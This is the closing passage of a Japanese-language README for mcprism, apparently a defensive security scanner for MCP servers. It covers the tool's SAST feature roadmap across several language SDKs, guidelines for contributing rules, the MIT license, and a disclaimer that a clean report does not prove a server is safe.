- [x] Scoop パッケージ
- [x] WinGet パッケージ
- [x] Homebrew formula
- [x] Nix パッケージ
- [x] `rmcp` ツールの Rust SAST
- [x] 公式 C# SDK の `[McpServerTool]` メソッドに対する初期 SAST
- [x] 具体的な型を使った呼び出しを通じ、特定できた C# helper をファイル間で追跡
- [x] Kotlin SDK の `server.addTool` コールバックと、同一ファイル・import 経由の範囲を限定した helper 追跡
- [x] Swift SDK の `withMethodHandler(CallTool.self)` ツールハンドラーに対する初期 SAST
- [x] Swift Package Manager の target スキャンで一意なトップレベル helper をファイル間追跡
- [ ] 動的ディスパッチ、戻り値、複雑なオブジェクトグラフへのデータフロー解析を拡張する。現在のファイル間・helper 追跡には範囲と言語ごとの制限があります。[詳細](../SAST.md)
- [ ] ライブ探査用の組み込みサンドボックス

## コントリビュート

Issue と PR を歓迎します。良いルール貢献は、信号が明確で決定論的、誤検出率の低いチェックです。`internal/rules` の下に追加し、OWASP MCP リスクにマップしてテストを含めてください。コード構成は [docs/ARCHITECTURE.md](../ARCHITECTURE.md) にあります。PR を開く前に `go vet ./... && go test ./...` を実行してください。

質問や使い方の共有は [GitHub Discussions](https://github.com/HUA503/mcprism/discussions) からどうぞ。

## ライセンス

[MIT](../../LICENSE) © mcprism contributors.

mcprism は防御ツールです。リスクを報告するもので、サーバーが安全であることを証明できず、レポートがきれいでも、よく分からないサーバーを信頼する理由にはなりません。

